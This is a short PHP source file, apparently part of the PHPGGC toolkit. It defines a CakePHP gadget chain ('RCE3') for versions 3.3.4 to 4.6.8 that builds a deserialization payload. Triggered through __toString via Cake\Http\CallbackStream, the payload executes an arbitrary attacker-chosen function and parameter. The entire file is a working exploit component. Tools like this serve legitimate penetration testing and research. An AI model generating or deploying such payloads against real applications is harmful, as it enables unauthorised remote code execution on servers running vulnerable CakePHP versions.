<?php

namespace GadgetChain\CakePHP;

class RCE3 extends \PHPGGC\GadgetChain\RCE\FunctionCall
{
    public static $version = '3.3.4 <= 4.6.8';
    public static $vector = '__toString';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'The parameter must not contain a backslash. The function receives a
    second argument, an empty array.';

    public function generate(array $parameters)
    {
        return new \Cake\Http\CallbackStream(
            $parameters['function'],
            $parameters['parameter']
        );
    }
}
